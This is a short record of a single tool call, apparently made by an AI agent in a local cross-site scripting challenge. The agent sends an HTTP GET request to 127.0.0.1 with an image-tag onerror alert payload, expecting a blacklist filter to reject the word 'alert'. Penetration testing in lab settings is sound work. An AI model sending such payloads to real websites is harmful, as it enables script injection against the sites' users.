# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 'Sorry you can't use: alert' filter message confirming alert keyword is blacklisted","directly_call_identifier":"test_img_onerror_alert_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cimg src=x onerror=alert('XSS')\u003e","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32796/page"}}
```

